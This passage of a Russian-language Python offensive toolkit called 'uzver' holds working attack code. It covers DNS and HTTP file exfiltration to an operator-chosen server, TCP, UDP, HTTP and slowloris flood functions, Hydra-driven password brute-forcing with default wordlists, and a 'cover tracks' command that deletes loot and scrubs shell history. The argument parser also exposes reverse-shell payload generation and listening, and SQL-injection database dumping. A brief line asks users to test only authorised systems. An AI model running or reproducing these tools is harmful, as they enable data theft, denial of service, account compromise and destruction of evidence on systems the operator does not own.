                sock = _socks5_connect(a.peer, a.port, timeout=25)
            except OSError as e:
                err(f"подключение: {e}")
                return
            except KeyboardInterrupt:
                warn("отменено")
                return
        else:
            head(f"чат → {a.peer}:{a.port}")
            try:
                sock = socket.create_connection((a.peer, a.port), timeout=15)
            except OSError as e:
                err(f"подключение: {e}")
                return
            except KeyboardInterrupt:
                warn("отменено")
                return
        sock.settimeout(None)
    else:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.bind((a.host, a.port))
        except OSError as e:
            err(f"chat: {e}")
            return
        srv.listen(1)
        head(f"чат: жду собеседника на {a.host}:{a.port} (Ctrl-C — отмена)")
        try:
            sock, addr = srv.accept()
        except KeyboardInterrupt:
            srv.close()
            warn("никто не подключился")
            return
        except OSError:
            srv.close()
            return
        srv.close()
        ok(f"подключился {addr[0]}:{addr[1]}")
    _chat_loop(sock, password)

# ─────────────────────────── exfil ──────────────────────────
def cmd_exfil_dns(a):
    if not 1 <= a.label <= 63:
        err("label должен быть 1..63 (DNS label)")
        return 2
    if not _ensure_direct("exfil dns"):
        return 69
    data = Path(a.file).read_bytes()
    if a.password:
        data = encrypt_blob(data, a.password)
    b32 = base64.b32encode(data).decode().rstrip("=").lower()
    step = a.label
    queries = [f"{i // step:05d}.{b32[i:i + step]}.{a.zone}"
               for i in range(0, len(b32), step)]
    if a.send:
        for q in queries:
            try:
                dns_query(q, "A", a.server, a.timeout)
            except Exception:
                pass
            time.sleep(a.jitter)
        ok(f"отправлено {len(queries)} запросов в {a.zone}")
        return
    print("\n".join(queries))
    ok(f"{len(queries)} запросов, {len(data)} байт данных")

def cmd_exfil_http(a):
    data = Path(a.file).read_bytes()
    if a.password:
        data = encrypt_blob(data, a.password)
    sid = uuid.uuid4().hex[:12]
    total = (len(data) + a.chunk - 1) // a.chunk
    sent = 0
    for idx, i in enumerate(range(0, len(data), a.chunk)):
        piece = data[i:i + a.chunk]
        r = http_fetch(a.url, a.timeout, "POST",
                       headers={"X-Chunk": f"{idx}/{total}", "X-Session": sid,
                                "Content-Type": "application/octet-stream"},
                       data=piece)
        if "error" in r:
            warn(f"чанк {idx}: {r['error']}")
            continue
        sent += len(piece)
        time.sleep(a.jitter * random.random())
    ok(f"сессия {sid}: {sent}/{len(data)} байт в {total} чанках")

# ──────────────────────────── ddos ──────────────────────────
async def _flood_tcp(host, port, deadline, rate):
    n = 0
    while time.time() < deadline:
        try:
            r, w = await asyncio.wait_for(asyncio.open_connection(host, port), 3)
            w.close()
            n += 1
        except Exception:
            pass
        if rate:
            await asyncio.sleep(1 / rate)
    return n

async def _flood_udp(host, port, deadline, rate, size):
    loop = asyncio.get_running_loop()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    n = 0
    while time.time() < deadline:
        try:
            await loop.sock_sendto(sock, os.urandom(size), (host, port))
            n += 1
        except Exception:
            pass
        if rate:
            await asyncio.sleep(1 / rate)
    sock.close()
    return n

async def _flood_http(host, port, deadline, rate, scheme):
    n = 0
    while time.time() < deadline:
        url = f"{scheme}://{host}:{port}/?{random.randint(0, 10 ** 6)}"
        r = await asyncio.to_thread(http_fetch, url, 5)
        if "error" not in r:
            n += 1
        if rate:
            await asyncio.sleep(1 / rate)
    return n

async def _slowloris(host, port, deadline, conns):
    socks = []
    for _ in range(conns):
        try:
            r, w = await asyncio.wait_for(asyncio.open_connection(host, port), 5)
            w.write(f"GET /?{random.randint(0, 9999)} HTTP/1.1\r\nHost: {host}\r\n".encode())
            await w.drain()
            socks.append(w)
        except Exception:
            pass
    while time.time() < deadline and socks:
        for w in list(socks):
            try:
                w.write(f"X-a: {random.random()}\r\n".encode())
                await w.drain()
            except Exception:
                socks.remove(w)
        await asyncio.sleep(10)
    for w in socks:
        w.close()
    return len(socks)

async def _run_all(tasks):
    return await asyncio.gather(*tasks)

def cmd_ddos(a):
    deadline = time.time() + a.duration
    if a.mode == "tcp":
        tasks = [_flood_tcp(a.target, a.port, deadline, a.rate) for _ in range(a.conns)]
    elif a.mode == "udp":
        tasks = [_flood_udp(a.target, a.port, deadline, a.rate, a.size)
                 for _ in range(a.conns)]
    elif a.mode == "http":
        tasks = [_flood_http(a.target, a.port, deadline, a.rate, a.scheme)
                 for _ in range(a.conns)]
    else:
        head(f"slowloris {a.target}:{a.port}, {a.conns} соединений, {a.duration} с")
        kept = asyncio.run(_slowloris(a.target, a.port, deadline, a.conns))
        ok(f"удержано соединений: {kept}")
        return
    head(f"{a.mode} → {a.target}:{a.port}, {a.conns} воркеров, {a.duration} с")
    counts = asyncio.run(_run_all(tasks))
    total = sum(counts)
    ok(f"операций: {total}, ~{total / max(a.duration, 1):.0f}/с")

# ─────────────────────────── brute ──────────────────────────
BRUTE_USERS = ("admin administrator root user test ftp postgres mysql api").split()
BRUTE_PASS = ("admin password 123456 12345678 1234 qwerty root toor "
              "admin123 pass test letmein welcome changeme").split()

def _wordlist(spec, default):
    if not spec:
        return list(default)
    spec = spec.strip()
    if spec.startswith("@"):
        try:
            return [w.strip() for w in Path(spec[1:]).read_text().splitlines()
                    if w.strip() and not w.startswith("#")]
        except OSError as e:
            err(f"словарь {spec[1:]}: {e}")
            return []
    return [w.strip() for w in spec.split(",") if w.strip()]

def _brute_ftp(host, port, user, pw, timeout):
    f = None
    try:
        f = ftplib.FTP()
        f.connect(host, port, timeout=timeout)
        f.login(user, pw)
        return True
    except ftplib.error_perm:
        return False
    except (OSError, EOFError):
        return None
    finally:
        if f is not None:
            try:
                f.quit()
            except Exception:
                pass

def _brute_basic(url, user, pw, timeout):
    tok = base64.b64encode(f"{user}:{pw}".encode()).decode()
    r = http_fetch(url, timeout=timeout, headers={"Authorization": f"Basic {tok}"})
    if "error" in r:
        return None
    return r.get("status") != 401

def _brute_form(url, user, pw, uf, pf, fail, timeout):
    data = urllib.parse.urlencode({uf: user, pf: pw}).encode()
    r = http_fetch(url, timeout=timeout, method="POST",
                   headers={"Content-Type": "application/x-www-form-urlencoded"},
                   data=data)
    if "error" in r:
        return None
    return fail not in r["body"].decode("utf-8", "replace")

def cmd_brute(a):
    hydra = _which("hydra")
    if not hydra:
        err("hydra не найдена в PATH; установите: sudo port install hydra")
        return 127
    if USE_TOR and not _require_tor_proxy():
        return 69
    users = _wordlist(a.users, BRUTE_USERS)
    pws = _wordlist(a.passwords, BRUTE_PASS)
    if not users or not pws:
        err("пустые словари")
        return
    if a.proto == "ftp":
        if not a.host:
            err("укажи хост: brute ftp 192.168.1.10")
            return
        target = f"{a.host}:{a.port}"
        host = a.host
        port = a.port

        module = "ftp"
    elif a.proto == "http":
        if not a.url:
            err("нужен --url, например --url http://site/admin/")
            return
        target = a.url

        parsed = urllib.parse.urlsplit(a.url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            err("--url должен быть полным http:// или https:// URL")
            return 2
        module = "http-get" if parsed.scheme == "http" else "https-get"
        target = parsed.hostname
        host = parsed.hostname
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
    else:
        if not (a.url and a.fail):
            err("нужны --url и --fail 'текст при неверном пароле'")
            return
        target = a.url

        parsed = urllib.parse.urlsplit(a.url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            err("--url должен быть полным http:// или https:// URL")
            return 2
        module = "http-post-form" if parsed.scheme == "http" else "https-post-form"
        target = parsed.hostname
        host = parsed.hostname
        port = parsed.port or (443 if parsed.scheme == "https" else 80)

    head(f"brute {a.proto} → {target}: {len(users)} логинов × {len(pws)} паролей")
    user_file = a.users[1:] if a.users and a.users.startswith("@") else _write_temp_words(users)
    pass_file = a.passwords[1:] if a.passwords and a.passwords.startswith("@") else _write_temp_words(pws)
    args = [hydra, "-I", "-L", user_file, "-P", pass_file, "-s", str(port), "-t", "4"]
    if a.stop:
        args.append("-f")
    if a.proto == "http-form":
        path = parsed.path or "/"
        if parsed.query:
            path += "?" + parsed.query
        form = (f"{path}:{urllib.parse.quote(a.user_field)}=^USER^&"
                f"{urllib.parse.quote(a.pass_field)}=^PASS^:F={a.fail}")
        args += [f"{module}://{host}", form]
    else:
        args.append(f"{module}://{host}")
    if a.timeout:
        args += ["-w", str(max(1, int(a.timeout)))]
    if getattr(a, "delay", 0):
        args += ["-W", str(max(1, int(a.delay)))]
    return _run(args)

# ─────────────────────────── wipe ──────────────────────────
def cmd_wipe(a):
    """Затереть файл безвозвратно: случайные байты поверх, потом удаление."""
    p = Path(a.file)
    if not p.is_file():
        err(f"не файл: {a.file}")
        return
    size = p.stat().st_size
    with open(p, "r+b") as f:
        for _ in range(a.passes):
            f.seek(0)
            f.write(os.urandom(size))
            f.flush()
            os.fsync(f.fileno())
    p.unlink()
    ok(f"{a.file}: {size} байт затёрто ({a.passes} прохода), файл удалён")

def cmd_clean(a):
    """Заметание следов: снести loot, scans, временные словари и историю."""
    targets = []
    for d in (LOOT, SCANS):
        if d.exists():
            targets += [p for p in d.iterdir() if p.is_file()]
    for name in ("brute-users.txt", "brute-pass.txt", "wordlist.txt"):
        p = ROOT / name
        if p.exists():
            targets.append(p)
    if not targets:
        ok("нечего чистить")
        return
    total = sum(p.stat().st_size for p in targets)
    if not a.yes:
        table([[p.name, p.stat().st_size, p.parent.name] for p in targets],
              ["файл", "байт", "папка"])
        try:
            ans = input(f"удалить {len(targets)} файлов ({total} байт)? [y/N] ")
        except EOFError:
            ans = ""
        if ans.strip().lower() not in ("y", "yes", "д", "да"):
            warn("отменено")
            return
    gone = 0
    for p in targets:
        try:
            p.unlink()
            gone += 1
        except OSError as e:
            warn(f"{p}: {e}")
    ok(f"удалено {gone} файлов, {total} байт")
    if a.history:
        hist = Path.home() / ".zsh_history"
        if not hist.exists():
            hist = Path.home() / ".bash_history"
        if hist.exists():
            before = hist.stat().st_size
            lines = hist.read_text(errors="replace").splitlines()
            hits = [ln for ln in lines if "uzver" in ln]
            if hits:
                hist.write_text("\n".join(ln for ln in lines if "uzver" not in ln) + "\n",
                                encoding="utf-8")
                ok(f"история {hist.name}: вычищено {len(hits)} строк "
                   f"({before} → {hist.stat().st_size} байт)")

# ─────────────────────────── hunt ───────────────────────────
def cmd_hunt(a):
    """Разведка → скан → веб → markdown одним прогоном."""
    if not _ensure_direct("hunt"):
        return 69
    t = a.target
    onion = _is_onion(t)
    t0 = time.perf_counter()
    L = [f"# uzver hunt: {t}",
         f"_собрано {time.strftime('%Y-%m-%d %H:%M:%S')}, uzver {VERSION}_", ""]
    head(f"hunt {t}")

    ips = [] if onion else resolve(t)
    ok(f"адреса: {', '.join(ips) or ('onion-сервис' if onion else 'нет A-записи')}")
    L += ["## Имена",
          ", ".join(ips) or ("onion-сервис Tor" if onion else "не разрешается"), ""]

    if not onion:
        L += ["## DNS", "", "| тип | ttl | значение |", "|---|---|---|"]
        for rt in ("A", "AAAA", "MX", "TXT", "NS", "CNAME"):
            try:
                recs, _ = dns_query(t, rt, a.server, 3.0)
            except Exception as e:
                L.append(f"| {rt} | - | ошибка: {e} |")
                continue
            if not recs:
                L.append(f"| {rt} | - | нет записи |")
            for r in recs:
                L.append(f"| {rt} | {r['ttl']} | {r['value']} |")
        L.append("")

    ports = parse_ports(a.ports) if a.ports else TOP_PORTS
    head(f"порты: {len(ports)}")
    if onion:
        res = scan_ports_onion(t, ports, a.timeout)
    else:
        res = asyncio.run(scan_ports(t, ports, a.timeout, a.conns))
    ok(f"открыто: {len(res)}")
    L += ["## Открытые порты", "", "| порт | сервис | баннер |", "|---|---|---|"]
    for p, b in res:
        L.append(f"| {p} | {SERVICES.get(p, '?')} | {_banner_text(b) or '-'} |")
    if not res:
        L.append("| - | - | ничего не открыто |")
    L.append("")

    L += ["## Веб"]
    web_hit = False
    for scheme, port in (("http", 80), ("https", 443), ("http", 8080), ("https", 8443)):
        if not any(p == port for p, _ in res):
            continue
        r = http_fetch(f"{scheme}://{t}:{port}/", a.timeout)
        if "error" in r:
            L += [f"### {scheme}://{t}:{port}", f"недоступен: {r['error']}", ""]
            continue
        web_hit = True
        text = r["body"].decode("utf-8", "replace")
        title = re.search(r"<title[^>]*>(.*?)</title>", text, re.S | re.I)
        h = {k.lower(): v for k, v in r["headers"].items()}
        hay = " ".join(f"{k}: {v}" for k, v in h.items()) + " " + text[:20000]
        tech = sorted({n for n, pat in TECH_SIGNS.items() if re.search(pat, hay, re.I)})
        L += [f"### {scheme}://{t}:{port}",
              f"- статус: {r['status']}, {r['ms']} мс",
              f"- заголовок страницы: "
              f"{(title.group(1).strip()[:100] if title else '-')}",
              f"- server: {h.get('server', '-')}",
              f"- технологии: {', '.join(tech) or '-'}",
              f"- нет заголовков: "
              f"{', '.join(x for x in SEC_HEADERS if x not in h) or 'все на месте'}",
              ""]
        ok(f"{scheme}:{port} → {r['status']} "
           f"{(title.group(1).strip()[:50] if title else '')}")
    if not web_hit:
        L += ["веб-портов не найдено", ""]

    if not onion and any(p == 443 for p, _ in res):
        L += ["## TLS"]
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with socket.create_connection((t, 443), timeout=8) as s:
                with ctx.wrap_socket(s, server_hostname=t) as ss:
                    cert = ss.getpeercert() or {}
                    ver = ss.version()
            L += [f"- версия: {ver}",
                  f"- владелец: {cert.get('subject')}",
                  f"- издатель: {cert.get('issuer')}",
                  f"- истекает: {cert.get('notAfter')}", ""]
        except Exception as e:
            L += [f"- не удалось: {e}", ""]

    L += ["## Следующий шаг", ""]
    if web_hit:
        L += [f"- `uzver web ffuf http://{t}/` — директории",
              f"- `uzver web nuclei http://{t}/` — уязвимости по шаблонам",
              f"- `uzver web crawl http://{t}/` — обход и параметры"]
    for p, _ in res:
        if p in (21, 22, 3306, 5432, 1433, 6379, 27017):
            L.append(f"- порт {p} ({SERVICES.get(p)}) — `uzver brute ftp {t}` "
                     f"или `uzver db brute mysql {t}`")
    L.append("")

    LOOT.mkdir(parents=True, exist_ok=True)
    safe = re.sub(r"[^A-Za-z0-9._-]", "_", t)
    out = LOOT / f"hunt-{safe}-{time.strftime('%Y%m%d-%H%M%S')}.md"
    out.write_text("\n".join(L), encoding="utf-8")
    ok(f"отчёт: {out}  ({time.perf_counter() - t0:.1f} с)")

# ─────────────────────────── report ──────────────────────────
def cmd_report(a):
    """Досье цели: DNS + whois + порты + веб + TLS → markdown в loot."""
    if not _ensure_direct("report"):
        return 69
    t = a.target
    onion = _is_onion(t)
    L = [f"# uzver report: {t}",
         f"_собрано {time.strftime('%Y-%m-%d %H:%M:%S')}, uzver {VERSION}_", ""]

    if onion:
        L += ["## Имена", "onion-сервис Tor — DNS не нужен", ""]
    else:
        ips = resolve(t)
        L += ["## Имена", ", ".join(ips) or "не разрешается", ""]

    if not onion:
        L += ["## DNS", "", "| тип | ttl | значение |", "|---|---|---|"]
        for rt in ("A", "AAAA", "MX", "TXT", "NS", "CNAME"):
            try:
                recs, _ = dns_query(t, rt, a.server, 3.0)
            except Exception as e:
                L.append(f"| {rt} | - | ошибка: {e} |")
                continue
            if not recs:
                L.append(f"| {rt} | - | нет записи |")
            for r in recs:
                L.append(f"| {rt} | {r['ttl']} | {r['value']} |")
        L.append("")

    if re.search(r"[A-Za-z]", t) and "." in t and not onion:
        L += ["## whois"]
        try:
            ref = _whois("whois.iana.org", t)
            m = re.search(r"^whois:\s*(\S+)", ref, re.M)
            server = m.group(1) if m else None
            text = _whois(server, t) if server else ref
            for line in text.splitlines():
                low = line.lower()
                if ":" in line and any(low.startswith(k) for k in
                                       ("domain", "registrar", "created", "paid-till",
                                        "status", "nserver", "org", "country")):
                    L.append("- " + line.strip())
        except OSError as e:
            L.append(f"недоступен: {e}")
        L.append("")

    head(f"report: скан {t} (top-порты)")
    if onion:
        res = scan_ports_onion(t, TOP_PORTS, 3.0)
    else:
        res = asyncio.run(scan_ports(t, TOP_PORTS, 2.0, 200))
    ok(f"портов открыто: {len(res)}")
    L += ["## Открытые порты", "", "| порт | сервис | баннер |", "|---|---|---|"]
    for p, b in res:
        L.append(f"| {p} | {SERVICES.get(p, '?')} | {_banner_text(b) or '-'} |")
    if not res:
        L.append("| - | - | ничего не открыто |")
    L.append("")

    L += ["## Веб"]
    for scheme, port in (("http", 80), ("https", 443), ("http", 8080), ("https", 8443)):
        if not any(p == port for p, _ in res):
            continue
        r = http_fetch(f"{scheme}://{t}:{port}/", a.timeout)
        if "error" in r:
            L += [f"### {scheme}://{t}:{port}", f"недоступен: {r['error']}", ""]
            continue
        text = r["body"].decode("utf-8", "replace")
        title = re.search(r"<title[^>]*>(.*?)</title>", text, re.S | re.I)
        h = {k.lower(): v for k, v in r["headers"].items()}
        L += [f"### {scheme}://{t}:{port}",
              f"- статус: {r['status']}, {r['ms']} мс",
              f"- заголовок страницы: {(title.group(1).strip()[:100] if title else '-')}",
              f"- server: {h.get('server', '-')}",
              f"- нет заголовков: "
              f"{', '.join(x for x in SEC_HEADERS if x not in h) or 'все на месте'}",
              ""]
    if not any(p in (80, 443, 8080, 8443) for p, _ in res):
        L.append("веб-портов не найдено")
    L.append("")

    if not onion and any(p == 443 for p, _ in res):
        L += ["## TLS"]
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((t, 443), timeout=8) as s:
                with ctx.wrap_socket(s, server_hostname=t) as ss:
                    cert = ss.getpeercert() or {}
            L += [f"- владелец: {cert.get('subject')}",
                  f"- издатель: {cert.get('issuer')}",
                  f"- истекает: {cert.get('notAfter')}", ""]
        except Exception as e:
            L += [f"- не удалось: {e}", ""]

    safe = re.sub(r"[^A-Za-z0-9._-]", "_", t)
    out = LOOT / f"report-{safe}-{time.strftime('%Y%m%d-%H%M%S')}.md"
    out.write_text("\n".join(L), encoding="utf-8")
    ok(f"отчёт: {out}")

# ─────────────────────────── install ───────────────────────
def cmd_install(a):
    """Создаёт лаунчер `uzver` в папке из PATH."""
    src = Path(__file__).resolve()
    bindir = (Path(a.bin).expanduser() if a.bin else
              (Path.home() / "bin" if os.name == "nt"
               else Path.home() / ".local" / "bin"))
    bindir.mkdir(parents=True, exist_ok=True)
    if os.name == "nt":
        launcher = bindir / "uzver.bat"
        launcher.write_text(f'@echo off\r\n"{sys.executable}" "{src}" %*\r\n',
                            encoding="mbcs")
    else:
        launcher = bindir / "uzver"
        launcher.write_text(f'#!/bin/sh\nexec "{sys.executable}" "{src}" "$@"\n',
                            encoding="utf-8")
        launcher.chmod(0o755)
    ok(f"лаунчер: {launcher}")
    paths = [Path(p).expanduser().resolve() for p in
             os.environ.get("PATH", "").split(os.pathsep) if p]
    if any(p == bindir.resolve() for p in paths):
        ok("готово: открой новое окно терминала и набери uzver")
    else:
        rc = Path.home() / (".bashrc" if os.environ.get("SHELL", "").endswith("bash")
                            else ".zshrc")
        path_line = f'export PATH="{bindir}:$PATH"'
        try:
            existing = rc.read_text(encoding="utf-8") if rc.exists() else ""
            if path_line not in existing:
                with rc.open("a", encoding="utf-8") as f:
                    if existing and not existing.endswith("\n"):
                        f.write("\n")
                    f.write(f"\n# uzver CLI\n{path_line}\n")
            warn(f"{bindir} добавлена в PATH в {rc}; перезапусти терминал")
        except OSError as e:
            warn(f"не удалось обновить {rc}: {e}")
            print(f"Добавь в {rc}:\n  {path_line}")

# ─────────────────────────── шелл ──────────────────────────
EPILOG = """\
Команды сгруппированы: recon (разведка), scan (сеть), web (веб), db (БД),
crypto (локальная криптография), а также brute, hydra, hunt, report, tor,
doctor, tools, tool-help, install, clean и другие. Подробности:
uzver <команда> --help. Например: uzver tool-help hping3.

Внешние инструменты и степень интеграции показываются командами uzver tools
и uzver doctor. Неустановленная программа или запись в списке не означает,
что для неё есть подкоманда. hping3 доступен как ограниченная ICMP-диагностика
(`net hping`, 1–10 запросов), John — для просмотра результатов локального
hash-файла (`crypto john-show`), Chisel — для вывода версии (`chisel-info`).
Для nmap через Tor доступен TCP connect scan; Masscan использует raw-пакеты
и работает напрямую.

Для всех сетевых проверок используйте только системы с разрешённым доступом.
"""

def build_parser():
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--json", action="store_true", default=argparse.SUPPRESS,
                        help="вывод в JSON")
    common.add_argument("--tor", action="store_true", default=argparse.SUPPRESS,
                        help="Tor для HTTP и _run; DNS/WHOIS/TCP идут напрямую")
    p = argparse.ArgumentParser(
        prog="uzver", parents=[common],
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description="uzver — лабораторный терминал: разведка, скан, веб, БД, "
                    "exfil, нагрузка.",
        epilog=EPILOG)
    p.set_defaults(json=False, tor=False)
    p.add_argument("-V", "--version", action="version", version=f"uzver {VERSION}")
    sub = p.add_subparsers(dest="cmd", required=True)

    sub.add_parser("tools", parents=[common],
                   help="какие внешние инструменты стоят").set_defaults(func=cmd_tools)
    sub.add_parser("doctor", parents=[common],
                   help="проверка окружения").set_defaults(func=cmd_doctor)

    cl = sub.add_parser("clean", parents=[common], help="заметание следов")
    cl.add_argument("--yes", action="store_true", help="без подтверждения")
    cl.add_argument("--history", action="store_true",
                    help="вычистить строки uzver из истории шелла")
    cl.set_defaults(func=cmd_clean)

    tw = sub.add_parser("tor", parents=[common], help="работа с Tor")
    tw.add_argument("action", choices=["check", "ip", "on", "off", "status", "wrap"])
    tw.add_argument("rest", nargs=argparse.REMAINDER, help="команда для wrap")
    tw.set_defaults(func=cmd_tor)

    r = sub.add_parser("recon", parents=[common], help="разведка")
    rs = r.add_subparsers(dest="sub", required=True)

    d = rs.add_parser("dns", parents=[common], help="DNS-записи")
    d.add_argument("name")
    d.add_argument("--type", default="ANY")
    d.add_argument("--server")
    d.set_defaults(func=cmd_recon_dns)

    w = rs.add_parser("whois", parents=[common], help="whois")
    w.add_argument("domain")
    w.set_defaults(func=cmd_recon_whois)

    t = rs.add_parser("tls", parents=[common], help="сертификат и шифры")
    t.add_argument("host")
    t.add_argument("--port", type=int, default=443)
    t.set_defaults(func=cmd_recon_tls)

    h = rs.add_parser("http", parents=[common],
                      help="заголовки, технологии, security-заголовки")
    h.add_argument("url")
    h.add_argument("--timeout", type=float, default=8)
    h.set_defaults(func=cmd_recon_http)

    s = rs.add_parser("sub", parents=[common], help="перебор поддоменов")
    s.add_argument("domain")
    s.add_argument("-w", "--wordlist")
    s.add_argument("--ct", action="store_true",
                   help="искать в логах Certificate Transparency (crt.sh)")
    s.add_argument("--threads", type=int, default=50)
    s.add_argument("--timeout", type=float, default=3)
    s.set_defaults(func=cmd_recon_sub)

    sf2 = rs.add_parser("subfinder", parents=[common],
                        help="subfinder: пассивные поддомены")
    sf2.add_argument("domain")
    sf2.add_argument("--all", action="store_true", help="все источники (медленнее)")
    sf2.set_defaults(func=cmd_recon_subfinder)

    hx = rs.add_parser("httpx", parents=[common], help="проверка веб-хоста через ProjectDiscovery httpx")
    hx.add_argument("url")
    hx.set_defaults(func=cmd_recon_httpx)

    ga = rs.add_parser("gau", parents=[common], help="известные URL из публичных архивов")
    ga.add_argument("domain")
    ga.add_argument("--threads", type=int, default=5)
    ga.add_argument("--subs", action="store_true")
    ga.set_defaults(func=cmd_recon_gau)

    sc = sub.add_parser("scan", parents=[common], help="сканирование")
    ss = sc.add_subparsers(dest="sub", required=True)

    sp = ss.add_parser("ports", parents=[common], help="TCP-connect скан")
    sp.add_argument("host")
    sp.add_argument("-p", "--ports", help="1-1024,22,80,443")
    sp.add_argument("--timeout", type=float, default=1.5)
    sp.add_argument("--conns", type=int, default=200)
    sp.add_argument("--save", action="store_true", help="сохранить базовый снимок")
    sp.add_argument("--diff", action="store_true", help="сравнить с базовым снимком")
    sp.set_defaults(func=cmd_scan_ports)

    sh = ss.add_parser("host", parents=[common], help="обзор хоста: top-порты + HTTP")
    sh.add_argument("host")
    sh.add_argument("--timeout", type=float, default=1.5)
    sh.add_argument("--conns", type=int, default=200)
    sh.set_defaults(func=cmd_scan_host)

    ss.add_parser("arp", parents=[common],
                  help="соседи по ARP-таблице").set_defaults(func=cmd_scan_arp)

    sn = ss.add_parser("net", parents=[common], help="TCP-пинг подсети")
    sn.add_argument("net", help="например 192.168.1.0/24")
    sn.add_argument("-p", "--ports",
                    help="порты-пробы, по умолчанию 80,443,22,445,3389,8080")
    sn.add_argument("--timeout", type=float, default=1.0)
    sn.add_argument("--conns", type=int, default=256)
    sn.set_defaults(func=cmd_scan_net)

    sfp = ss.add_parser("fast", parents=[common],
                        help="masscan-обзор подсети (нужен root)")
    sfp.add_argument("net", help="например 192.168.1.0/24")
    sfp.add_argument("-p", "--ports", default="1-65535")
    sfp.add_argument("--rate", type=int, default=1000, help="пакетов в секунду")
    sfp.set_defaults(func=cmd_scan_fast)

    snm = ss.add_parser("nmap", parents=[common], help="nmap -sV -sC")
    snm.add_argument("host")
    snm.add_argument("-p", "--ports")
    snm.add_argument("--udp", action="store_true")
    snm.add_argument("--os", action="store_true")
    snm.set_defaults(func=cmd_scan_nmap)

    wb = sub.add_parser("web", parents=[common], help="веб-проверки")
    ws = wb.add_subparsers(dest="sub", required=True)

    wd = ws.add_parser("dir", parents=[common], help="перебор путей (stdlib)")
    wd.add_argument("url")
    wd.add_argument("-w", "--wordlist")
    wd.add_argument("--ext", help="php,html,txt")
    wd.add_argument("--codes", help="200,301,302,403")
    wd.add_argument("--threads", type=int, default=30)
    wd.add_argument("--timeout", type=float, default=8)
    wd.set_defaults(func=cmd_web_dir)

    wff = ws.add_parser("ffuf", parents=[common], help="ffuf: быстрый фаззинг")
    wff.add_argument("url")
    wff.add_argument("-w", "--wordlist")
    wff.add_argument("--ext", help="php,html,txt")
    wff.add_argument("--codes", help="200,204,301,302,307,401,403")
    wff.add_argument("--threads", type=int, default=40)
    wff.set_defaults(func=cmd_web_ffuf)

    wnu = ws.add_parser("nuclei", parents=[common],
                        help="nuclei: уязвимости по шаблонам")
    wnu.add_argument("url")
    wnu.add_argument("--severity", default="critical,high,medium")
    wnu.add_argument("--tags")
    wnu.set_defaults(func=cmd_web_nuclei)

    wf = ws.add_parser("fuzz", parents=[common], help="фаззинг параметров")
    wf.add_argument("url")
    wf.add_argument("--param")
    wf.add_argument("--kind", default="all", help="xss,sqli,lfi,redirect,ssti,all")
    wf.add_argument("--timeout", type=float, default=8)
    wf.set_defaults(func=cmd_web_fuzz)

    wc = ws.add_parser("crawl", parents=[common], help="обход ссылок")
    wc.add_argument("url")
    wc.add_argument("--depth", type=int, default=2)
    wc.add_argument("--max", type=int, default=100)
    wc.add_argument("--timeout", type=float, default=8)
    wc.set_defaults(func=cmd_web_crawl)

    ka = ws.add_parser("katana", parents=[common], help="crawl через ProjectDiscovery Katana")
    ka.add_argument("url")
    ka.add_argument("--depth", type=int, default=2)
    ka.add_argument("--jsonl", action="store_true")
    ka.set_defaults(func=cmd_web_katana)

    bn = sub.add_parser("bench", parents=[common], help="контролируемый HTTP benchmark своего сервиса")
    bns = bn.add_subparsers(dest="sub", required=True)
    bh = bns.add_parser("http", parents=[common])
    bh.add_argument("url")
    bh.add_argument("-n", "--requests", type=int, default=100)
    bh.add_argument("-c", "--concurrency", type=int, default=5)
    bh.set_defaults(func=cmd_bench_http)

    dbp = sub.add_parser("db", parents=[common],
                         help="взлом и работа с БД (sqlmap/patator)")
    dbs = dbp.add_subparsers(dest="sub", required=True)

    d1 = dbs.add_parser("sqli", parents=[common], help="SQL-инъекция: базы цели")
    d1.add_argument("url")
    d1.set_defaults(func=cmd_db_sqli)

    d2 = dbs.add_parser("tables", parents=[common], help="таблицы базы")
    d2.add_argument("url")
    d2.add_argument("-D", "--db", required=True)
    d2.set_defaults(func=cmd_db_tables)

    d3 = dbs.add_parser("dump", parents=[common], help="выкачать таблицу/базу")
    d3.add_argument("url")
    d3.add_argument("-D", "--db", required=True)
    d3.add_argument("-T", "--table")
    d3.set_defaults(func=cmd_db_dump)

    d4 = dbs.add_parser("shell", parents=[common], help="SQL-шелл: правка чужой БД")
    d4.add_argument("url")
    d4.set_defaults(func=cmd_db_shell)

    d5 = dbs.add_parser("brute", parents=[common],
                        help="аудит учётных данных СУБД через Hydra")
    d5.add_argument("proto", choices=["mysql", "mssql", "postgres"])
    d5.add_argument("host")
    d5.add_argument("--port", type=int, default=0)
    d5.add_argument("--users", help="admin,root или @словарь.txt")
    d5.add_argument("--passwords", help="pass,123 или @словарь.txt")
    d5.set_defaults(func=cmd_db_brute)

    pl = sub.add_parser("payload", parents=[common], help="генератор реверс-шеллов")
    ps = pl.add_subparsers(dest="action", required=True)
    ps.add_parser("list", parents=[common]).set_defaults(func=cmd_payload, action="list")
    pg = ps.add_parser("gen", parents=[common])
    pg.add_argument("kind", help=", ".join(SHELLS))
    pg.add_argument("--lhost", required=True)
    pg.add_argument("--lport", required=True)
    pg.add_argument("--encode", default="none", choices=["none", "b64", "url", "hex"])
    pg.set_defaults(func=cmd_payload, action="gen")

    li = sub.add_parser("listen", parents=[common], help="ловец реверс-шеллов")
    li.add_argument("port", type=int)
    li.add_argument("--host", default="0.0.0.0")
    li.add_argument("--timeout", type=float, default=0,
                   help="сколько ждать подключения, 0 = бесконечно")
    li.set_defaults(func=cmd_listen)

    ch = sub.add_parser("chat", parents=[common], help="шифрованный чат без истории")
    ch.add_argument("port", type=int, nargs="?", help="порт")
    ch.add_argument("--peer", help="хост или .onion — клиентский режим")
    ch.add_argument("--host", default="0.0.0.0", help="адрес ожидания (режим сервера)")
    ch.add_argument("-p", "--password", help="общий пароль")
    ch.set_defaults(func=cmd_chat)

    cr = sub.add_parser("crypto", parents=[common], help="шифрование, хеши, стего")
    cs = cr.add_subparsers(dest="action", required=True)

    ce = cs.add_parser("enc", parents=[common])
    ce.add_argument("file")
    ce.add_argument("-p", "--password")
    ce.add_argument("-o", "--out")
    ce.set_defaults(func=cmd_crypto_enc)

